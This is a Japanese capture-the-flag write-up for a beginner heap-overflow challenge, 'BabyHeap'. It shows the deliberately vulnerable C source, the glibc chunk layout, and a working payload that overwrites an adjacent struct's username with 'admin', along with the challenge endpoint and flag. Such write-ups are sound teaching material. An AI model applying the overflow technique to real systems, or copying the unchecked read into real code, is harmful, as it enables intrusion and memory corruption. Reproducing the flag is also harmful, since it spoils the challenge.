---
title: "隣のチャンクを書き換えるヒープのあふれ｜BSides Algiers 2k26 BabyHeap writeup"
slug: bsides-2k26-baby-heap
date: 2026-12-19
kind: writeup
field: security
summary: "malloc(0x20) の領域に 0x100 バイト読み込む、ヒープのあふれの入門問題。チャンクのサイズ欄を元の値で書き戻しつつ、隣のチャンクのユーザー名を admin に書き換えるまでの記録。"
comment: "サイズ欄を元の値で書き戻すのを忘れると、そこで落ちる。ヒープは周りを壊さずに書く丁寧さが大事なんだよな。"
draft: true
status: "⏳ 2026/12/31 公開予定"
queue: 7
---

BSides Algiers 2k26 CTF の warmup / pwn の問題「BabyHeap」の writeup。ヒープの上で隣り合うチャンクを、あふれで書き換える。

> Write a short bio. Only admin gets the flag.

- 接続先: `nc warmup-baby-heap.challenges.bsides.shellmates.club 12003`
- 配布物: `chall`（x86-64 ELF）・`main.c`・`Dockerfile`
- フラグ: `shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}`

## 最初に見たもの

```c
struct account {
    char user[16];
};

int main(void) {
    ...
    char *bio = malloc(0x20);
    struct account *acc = malloc(sizeof(struct account));
    strcpy(acc->user, "guest");

    printf("Bio: ");
    read(0, bio, 0x100);                   // 0x20 の領域に 0x100 バイト読む

    printf("Logged in as: %s\n", acc->user);
    if (strcmp(acc->user, "admin") == 0)
        win();                             // flag.txt を出す
    puts("Admins only.");
    return 0;
}
```

ビルドは `gcc main.c -o chall`（守りは既定どおり全部あり）。ただしこの問題はスタックも番地も触らないので関係ない。

## 穴

ヒープのあふれ。`bio` と `acc` は続けて `malloc` されるので、ヒープの上で隣り合う。`bio` に 0x100 バイト読めるので、`acc->user` まで書ける。

## 攻め方

1. ヒープの並びを考える。glibc の `malloc` は、利用者の領域の前に 16 バイトの管理情報（prev_size と size）を置く。`malloc(0x20)` のチャンクは全体で 0x30。

   ```
   bio - 0x10   | prev_size | size = 0x31 |   ← bio のチャンクの頭
   bio          | 利用者の領域 0x20 バイト              |
   bio + 0x20   | prev_size | size = 0x21 |   ← acc のチャンクの頭
   bio + 0x30   | acc->user (16 バイト)                 |
   ```

   `bio + 0x20` の 8 バイト（次のチャンクの prev_size の欄）は、`bio` が使用中の間は `bio` の利用者の領域として使ってよい場所。なので「利用者の領域」は実質 0x28 バイトで、そのあとに `acc` のサイズ欄（8 バイト）、その次が `acc->user`。

   `bio` から `acc->user` までの距離は **0x30**。

2. 送る中身。

   ```python
   payload = b"A" * 0x28 + struct.pack("<Q", 0x21) + b"admin\x00"
   ```

   - `A` × 0x28: `bio` の領域を埋める
   - `0x21`: `acc` のチャンクのサイズ欄を、元の値のまま書き戻す
   - `admin\0`: `acc->user` を書き換える

3. `strcmp(acc->user, "admin") == 0` が成り立ち、`win()` がフラグを出す。

サイズ欄はこのあと `free` されないので壊しても動くが、書き戻しておくと、あとで `free` や `malloc` が走る問題でも同じ手が使える。

## 実行結果

```
Bio: Logged in as: admin
shellmates{h34p_chunks_l1v3_n3xt_d00r_t00}
```

## 学び

- ヒープでも「隣を書き換える」はスタックと同じ。違いは、間に管理情報（サイズ欄）が挟まること。
- `malloc(n)` のチャンクの大きさは「n + 8 を 16 の倍数に切り上げ（最小 0x20）」。`malloc(0x20)` → 0x30、`malloc(16)` → 0x20。
